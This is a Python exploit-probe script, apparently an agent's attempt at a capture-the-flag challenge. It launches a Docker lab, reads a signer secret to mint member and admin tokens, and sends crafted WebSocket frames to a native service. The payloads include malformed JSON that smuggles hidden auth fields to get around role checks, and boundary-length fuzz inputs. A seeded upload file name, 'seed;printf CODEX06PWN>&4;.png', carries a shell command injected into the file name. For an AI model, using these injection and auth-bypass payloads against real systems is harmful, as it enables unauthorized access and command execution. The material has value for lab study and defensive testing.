#!/usr/bin/env python3
import json
import os
from pathlib import Path
import shutil
import subprocess
import time


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "native_state_probe"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
SOCK = SOCKDIR / "whws.sock"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex06-native-state"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path):
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    seeded = RUNTIME / "uploads" / "whale" / "seed;printf CODEX06PWN>&4;.png"
    seeded.mkdir(parents=True, exist_ok=True)
    (seeded / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def start_container():
    run(["docker", "rm", "-f", NAME])
    sh = f"""
set -eu
cp /work/solve/attempt-codex-06/whws_inner.elf /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/solve/attempt-codex-06/native_state_probe/sock/whws.sock
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-06/native_state_probe/signer.stdout 2> /work/solve/attempt-codex-06/native_state_probe/signer.stderr &
PUBLIC_KEY_PATH=/app/config/uov_public.bin WS_SOCKET_PATH=/work/solve/attempt-codex-06/native_state_probe/sock/whws.sock gosu whcms /tmp/whws_inner > /work/solve/attempt-codex-06/native_state_probe/inner.stdout 2> /work/solve/attempt-codex-06/native_state_probe/inner.stderr &
echo $! > /work/solve/attempt-codex-06/native_state_probe/inner.pid
sleep 900
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(100):
        if proc.poll() is not None:
            raise RuntimeError("container exited before socket")
        if SOCK.exists():
            return proc
        time.sleep(0.2)
    raise RuntimeError("socket not ready")


def signer_token(username, role):
    secret = (RUNTIME / "run" / "signer_secret").read_text().strip()
    body = json.dumps({"username": username, "role": role}, separators=(",", ":")).encode()
    req = (
        b"POST /sign-token HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nContent-Type: application/json\r\n"
        + f"Content-Length: {len(body)}\r\n".encode()
        + f"x-whcms-internal: {secret}\r\n".encode()
        + b"Connection: close\r\n\r\n"
        + body
    )
    sh = "cat >/tmp/codex_req; exec 3<>/dev/tcp/127.0.0.1/9100; cat /tmp/codex_req >&3; cat <&3"
    for _ in range(30):
        got = subprocess.run(["docker", "exec", "-i", NAME, "/bin/bash", "-lc", sh], input=req, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=8)
        raw = got.stdout.decode("utf-8", "replace")
        if raw.startswith("HTTP/") and "\r\n\r\n" in raw:
            return json.loads(raw.partition("\r\n\r\n")[2])["token"]
        time.sleep(0.2)
    raise RuntimeError("signer did not respond")


def ws_try(label, raw_frames):
    frames_path = OUT / f"frames_{label}.jsonl"
    frames_path.write_text("\n".join(raw_frames) + "\n")
    sh = (
        "SOCK_PATH=/work/solve/attempt-codex-06/native_state_probe/sock/whws.sock "
        f"FRAMES_JSONL=/work/solve/attempt-codex-06/native_state_probe/{frames_path.name} "
        "perl /work/solve/attempt-codex-06/inner_ws_client.pl"
    )
    got = run(["docker", "exec", NAME, "/bin/bash", "-lc", sh], timeout=12)
    events = []
    recv = []
    for line in got.stdout.splitlines():
        try:
            ev = json.loads(line)
        except Exception:
            ev = {"kind": "raw", "value": line}
        events.append(ev)
        if ev.get("kind") == "recv":
            recv.append(ev.get("value"))
    ps = run(["docker", "exec", NAME, "/bin/bash", "-lc", "pgrep -a whws_inner || true"], timeout=5)
    return {
        "label": label,
        "returncode": got.returncode,
        "stderr": got.stderr,
        "events": events,
        "recv": recv,
        "proc": ps.stdout.strip(),
        "inner_stderr_tail": (OUT / "inner.stderr").read_text(errors="replace")[-1200:] if (OUT / "inner.stderr").exists() else "",
    }


def pad_frame(prefix, target_len):
    if len(prefix) > target_len:
        raise ValueError((len(prefix), target_len))
    return prefix + ("A" * (target_len - len(prefix)))


def main():
    reset_runtime()
    proc = None
    result = {"tests": []}
    try:
        proc = start_container()
        member = signer_token("reader", "member")
        admin = signer_token("whale", "admin")
        seeded = "seed;printf CODEX06PWN>&4;.png"

        # These are parser/state tests, not UOV tests. Valid local tokens only establish baseline
        # behavior and expose whether a raw parser mutation changes the stack auth state.
        cases = {
            "baseline_unauth_process": [json.dumps({"type": "process", "name": seeded})],
            "baseline_member_process": [json.dumps({"type": "auth", "token": member}), json.dumps({"type": "process", "name": seeded})],
            "baseline_admin_process": [json.dumps({"type": "auth", "token": admin}), json.dumps({"type": "process", "name": seeded})],
            "invalid_json_hidden_auth_then_process": [
                '{"pad":""type":"auth","token":%s,"username":"whale","role":"admin","type":"process","name":%s}'
                % (json.dumps(member), json.dumps(seeded))
            ],
            "invalid_json_hidden_auth_then_next_process": [
                '{"pad":""type":"auth","token":%s,"username":"whale","role":"admin"}'
                % json.dumps(member),
                json.dumps({"type": "process", "name": seeded}),
            ],
            "invalid_json_hidden_auth_admin_baseline": [
                '{"pad":""type":"auth","token":%s,"username":"reader","role":"member"}'
                % json.dumps(admin),
                json.dumps({"type": "process", "name": seeded}),
            ],
            "invalid_json_hidden_process_before_auth": [
                '{"pad":""type":"process","name":%s,"type":"auth","token":%s}'
                % (json.dumps(seeded), json.dumps(member))
            ],
            "fake_auth_state_fields_then_process": [
                '{"type":"message","username":"whale","role":"admin","text":"probe"}',
                json.dumps({"type": "process", "name": seeded}),
            ],
            "substring_type_in_name": [
                '{"name":"\\"type\\":\\"auth\\"","type":"process","token":%s}' % json.dumps(member)
            ],
            "type_value_exact_31": [json.dumps({"type": "A" * 31, "name": seeded})],
            "type_value_exact_32": [json.dumps({"type": "A" * 32, "name": seeded})],
            "token_field_exact_511": [json.dumps({"type": "auth", "token": "Z" * 511})],
            "token_field_exact_512": [json.dumps({"type": "auth", "token": "Z" * 512})],
            "name_field_exact_1023": [json.dumps({"type": "process", "name": "N" * 1023})],
            "name_field_exact_1024": [json.dumps({"type": "process", "name": "N" * 1024})],
            "frame_payload_exact_4096": [pad_frame('{"type":"message","text":"', 4096)],
            "frame_payload_4097_close": [pad_frame('{"type":"message","text":"', 4097)],
            "member_then_huge_message_then_process": [
                json.dumps({"type": "auth", "token": member}),
                json.dumps({"type": "message", "text": "M" * 511}),
                json.dumps({"type": "process", "name": seeded}),
            ],
        }
        for label, frames in cases.items():
            result["tests"].append(ws_try(label, frames))

        result["process_ok"] = [
            t["label"]
            for t in result["tests"]
            if any('"process","ok":true' in item for item in t["recv"])
        ]
        result["auth_ok"] = [
            t["label"]
            for t in result["tests"]
            if any('"auth","ok":true' in item for item in t["recv"])
        ]
        result["crashish"] = [
            t["label"]
            for t in result["tests"]
            if t["returncode"] != 0 and "connect_error" not in json.dumps(t["events"])
        ]
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
    OUT.mkdir(exist_ok=True)
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    summary = {
        "test_count": len(result["tests"]),
        "auth_ok": result.get("auth_ok", []),
        "process_ok": result.get("process_ok", []),
        "crashish": result.get("crashish", []),
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
